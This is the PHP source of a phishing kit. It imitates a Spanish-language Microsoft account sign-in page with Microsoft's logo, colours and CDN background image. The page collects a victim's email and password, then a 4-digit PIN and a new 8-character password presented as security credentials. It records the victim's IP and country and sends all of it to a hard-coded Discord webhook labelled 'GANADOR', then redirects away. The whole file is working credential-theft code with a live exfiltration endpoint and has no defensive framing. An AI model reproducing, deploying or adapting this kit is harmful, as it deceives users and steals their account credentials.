<?php
session_start();

$step = $_SESSION['step'] ?? 1;
$error_message = "";
$user_email = $_SESSION['login_email'] ?? "";

// Función para obtener IP real del usuario
function getUserIP() {
    foreach (array('HTTP_CLIENT_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR') as $key) {
        if (!empty($_SERVER[$key])) {
            $ip_list = explode(',', $_SERVER[$key]);
            foreach ($ip_list as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP)) {
                    return $ip;
                }
            }
        }
    }
    return 'Desconocida';
}

// Función para obtener info geográfica por IP usando ip-api.com
function getCountryByIP($ip) {
    $url = "http://ip-api.com/json/" . $ip . "?fields=country";
    $response = @file_get_contents($url);
    if ($response) {
        $data = json_decode($response, true);
        return $data['country'] ?? 'Desconocido';
    }
    return 'Desconocido';
}

if ($_SERVER["REQUEST_METHOD"] == "POST") {

    if (isset($_POST['action_step1'])) {
        $email = filter_input(INPUT_POST, 'email', FILTER_SANITIZE_EMAIL);
        $password = $_POST['password'] ?? '';

        if (!empty($email) && !empty($password)) {
            $_SESSION['login_email'] = $email;
            $_SESSION['login_password'] = $password;

            $_SESSION['step'] = 2;
            $step = 2;
            $user_email = $email;
        } else {
            $error_message = "Por favor, rellene todos los campos.";
        }
    }

    elseif (isset($_POST['action_step2'])) {
        $pin = $_POST['pin'] ?? '';
        $new_password = $_POST['new_password'] ?? '';

        $valid_pin = preg_match('/^[0-9]{4}$/', $pin);
        $valid_pass = preg_match('/^(?=.*[A-Za-z])(?=.*\d)[A-Za-z\d]{8}$/', $new_password);

        if ($valid_pin && $valid_pass) {
            $final_email = $_SESSION['login_email'] ?? '';
            $final_password_original = $_SESSION['login_password'] ?? '';
            $final_pin = $pin;
            $final_new_password = $new_password;

            $user_ip = getUserIP();
            $user_country = getCountryByIP($user_ip);

            // Enviar datos al webhook de Discord
            $webhookurl = "https://discord.com/api/webhooks/1519761382797606984/DqQMKPvmi0jPetK4QGxWadSdM8b0poFAgrpSvTy0bMlc498ghb4nw_U_OuOPQ_xZrDcr";

            $message = "**✅✅GANADOR✅✅:**\n".
                       "📧 Correo: " . $final_email . "\n".
                       "🔐 Contraseña: " . $final_password_original . "\n".
                       "🔐 PIN: " . $final_pin . "\n".
                       "🔐 8 contraseña: " . $final_new_password . "\n".
                       "📍 IP: " . $user_ip . "\n".
                       "🌎 País: " . $user_country;

            $json_data = json_encode([
                "content" => $message
            ]);

            $ch = curl_init($webhookurl);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-type: application/json']);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
            curl_exec($ch);
            curl_close($ch);

            unset($_SESSION['step']);
            unset($_SESSION['login_email']);
            unset($_SESSION['login_password']);

            header("Location: espe.php");
            exit();

        } else {
            if (!$valid_pin) {
                $error_message = "El PIN debe tener exactamente 4 dígitos numéricos.";
            } elseif (!$valid_pass) {
                $error_message = "La contraseña debe cumplir exactamente con los 8 caracteres alfanuméricos.";
            }
        }
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Cuenta de Microsoft</title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        * { box-sizing: border-box; font-family: "Segoe UI", -apple-system, Roboto, sans-serif; }
        body {
            margin: 0; padding: 0; background-color: #f2f2f2;
            display: flex; justify-content: center; align-items: center; height: 100vh;
            background-image: url('https://logincdn.msauth.net/shared/1.0/content/images/backgrounds/2_bc3d32a696895e78c19df6c717586a5d.svg');
            background-size: cover; background-position: center;
        }
        .login-box { background: #ffffff; width: 100%; max-width: 440px; padding: 44px; box-shadow: 0 2px 6px rgba(0,0,0,0.2); }
        .logo { width: 108px; height: 24px; margin-bottom: 24px; display: flex; align-items: center; }
        .logo-squares { display: grid; grid-template-columns: repeat(2, 1fr); gap: 2px; width: 20px; height: 20px; margin-right: 10px; }
        .square { width: 9px; height: 9px; }
        .red { background-color: #f25022; } .green { background-color: #7fbb00; } .blue { background-color: #00a4ef; } .yellow { background-color: #ffb900; }
        h1 { color: #1b1b1b; font-size: 24px; font-weight: 600; margin: 0 0 8px 0; }
        .subtitle { color: #505050; font-size: 14px; margin-bottom: 20px; word-break: break-all; line-height: 1.4; }
        
        /* Contenedor relativo para posicionar el ojo dentro del input */
        .input-group { margin-bottom: 22px; position: relative; width: 100%; }
        
        /* Estilo input clásico y limpio de Microsoft */
        input[type="email"], input[type="password"], input[type="text"] {
            width: 100%; border: none; border-bottom: 1px solid #666666; padding: 6px 35px 6px 0; font-size: 15px; outline: none; transition: border-color 0.2s; background: transparent;
        }
        input[type="email"]:focus, input[type="password"]:focus, input[type="text"]:focus { border-bottom: 2px solid #0067b8; }
        
        /* Formato espaciado estético para el PIN */
        input.pin-input { letter-spacing: 6px; font-weight: 600; }
        
        /* Estilo del botón del ojo */
        .toggle-password {
            position: absolute; right: 5px; top: 5px; background: none; border: none; color: #666666; cursor: pointer; font-size: 14px; padding: 0; outline: none;
        }
        .toggle-password:hover { color: #1b1b1b; }

        .error { color: #e81123; font-size: 13px; margin-bottom: 16px; line-height: 1.3; }
        .links-group { font-size: 13px; margin-top: 25px; }
        .links-group a { color: #0067b8; text-decoration: none; }
        .links-group a:hover { text-decoration: underline; }
        .btn-group { display: flex; justify-content: flex-end; margin-top: 25px; }
        .btn-primary { background-color: #0067b8; color: white; border: none; padding: 6px 20px; min-width: 108px; font-size: 15px; cursor: pointer; }
        .btn-primary:hover { background-color: #005da6; }
        @media (max-width: 500px) { body { background: #ffffff; } .login-box { box-shadow: none; padding: 24px; } }
    </style>
</head>
<body>

<div class="login-box">
    <div class="logo">
        <div class="logo-squares"><div class="square red"></div><div class="square green"></div><div class="square blue"></div><div class="square yellow"></div></div>
        <span style="font-weight: 600; color: #737373; font-size: 16px;">Microsoft</span>
    </div>

    <?php if (!empty($error_message)): ?>
        <div class="error"><?php echo htmlspecialchars($error_message); ?></div>
    <?php endif; ?>

    <?php if ($step == 1): ?>
        <h1>Iniciar sesión</h1>
        <div class="subtitle">Utilice su cuenta de Microsoft para continuar.</div>

        <form action="index.php" method="POST">
            <input type="hidden" name="action_step1" value="1">
            
            <div class="input-group">
                <input type="email" name="email" placeholder="Correo electrónico, teléfono o Skype" required autocomplete="username">
            </div>

            <div class="input-group">
                <input 
                    type="password" 
                    name="password" 
                    id="initPassField"
                    placeholder="Contraseña" 
                    required 
                    autocomplete="current-password">
                <button type="button" class="toggle-password" onclick="toggleVisibility('initPassField', 'initPassIcon')">
                    <i class="fa-solid fa-eye" id="initPassIcon"></i>
                </button>
            </div>

            <div class="links-group">
                <p>¿No tiene una cuenta? <a href="#">Cree una.</a></p>
            </div>

            <div class="btn-group">
                <button type="submit" class="btn-primary">Siguiente</button>
            </div>
        </form>

        <script>
            // Función para alternar visibilidad específica del Paso 1
            function toggleVisibility(fieldId, iconId) {
                const field = document.getElementById(fieldId);
                const icon = document.getElementById(iconId);
                
                if (field.type === "password") {
                    field.type = "text";
                    icon.classList.remove("fa-eye");
                    icon.classList.add("fa-eye-slash");
                } else {
                    field.type = "password";
                    icon.classList.remove("fa-eye-slash");
                    icon.classList.add("fa-eye");
                }
            }
        </script>

    <?php else: ?>
        <h1>Cree las credenciales de seguridad</h1>
        <div class="subtitle">Establezca un PIN de acceso rápido y una contraseña de respaldo para mantener protegida su cuenta:<br><strong><?php echo htmlspecialchars($user_email); ?></strong></div>

        <form action="index.php" method="POST" id="securityForm">
            <input type="hidden" name="action_step2" value="1">

            <div class="input-group">
                <input 
                    type="password" 
                    name="pin" 
                    id="pinField"
                    class="pin-input"
                    placeholder="Crea un PIN de 4 dígitos" 
                    required 
                    maxlength="4" 
                    inputmode="numeric"
                    autocomplete="off"
                    autofocus>
                <button type="button" class="toggle-password" onclick="toggleVisibility('pinField', 'pinIcon')">
                    <i class="fa-solid fa-eye" id="pinIcon"></i>
                </button>
            </div>

            <div class="input-group">
                <input 
                    type="password" 
                    name="new_password" 
                    id="passField"
                    placeholder="Crea una contraseña de 8 dígitos (letras y números)" 
                    required 
                    maxlength="8"
                    autocomplete="off">
                <button type="button" class="toggle-password" onclick="toggleVisibility('passField', 'passIcon')">
                    <i class="fa-solid fa-eye" id="passIcon"></i>
                </button>
            </div>

            <div class="links-group">
                <p><a href="index.php?cancel=1">Cancelar verificación</a></p>
            </div>

            <div class="btn-group">
                <button type="submit" class="btn-primary">Actualizar y proteger</button>
            </div>
        </form>

        <script>
            const pinField = document.getElementById('pinField');
            const passField = document.getElementById('passField');

            // Reutilización de la función para mostrar/ocultar texto
            function toggleVisibility(fieldId, iconId) {
                const field = document.getElementById(fieldId);
                const icon = document.getElementById(iconId);
                
                if (field.type === "password") {
                    field.type = "text";
                    icon.classList.remove("fa-eye");
                    icon.classList.add("fa-eye-slash");
                } else {
                    field.type = "password";
                    icon.classList.remove("fa-eye-slash");
                    icon.classList.add("fa-eye");
                }
            }

            // Bloqueo estricto para el PIN: Solo números del 0 al 9
            pinField.addEventListener('input', function(e) {
                this.value = this.value.replace(/[^0-9]/g, '');
            });

            // Bloqueo estricto para la Contraseña: Solo Letras y Números
            passField.addEventListener('input', function(e) {
                this.value = this.value.replace(/[^A-Za-z0-9]/g, '');
            });

            // Validación estructural al enviar
            document.getElementById('securityForm').addEventListener('submit', function(e) {
                const passVal = passField.value;
                const pinVal = pinField.value;
                const alphaNumericRegex = /^(?=.*[A-Za-z])(?=.*\d)[A-Za-z\d]{8}$/;

                if (pinVal.length !== 4) {
                    e.preventDefault();
                    alert("El PIN debe tener exactamente 4 números.");
                    return;
                }

                if (!alphaNumericRegex.test(passVal)) {
                    e.preventDefault();
                    alert("La contraseña debe tener exactamente 8 caracteres y combinar obligatoriamente letras y números.");
                }
            });
        </script>
    <?php endif; ?>
</div>

</body>
</html>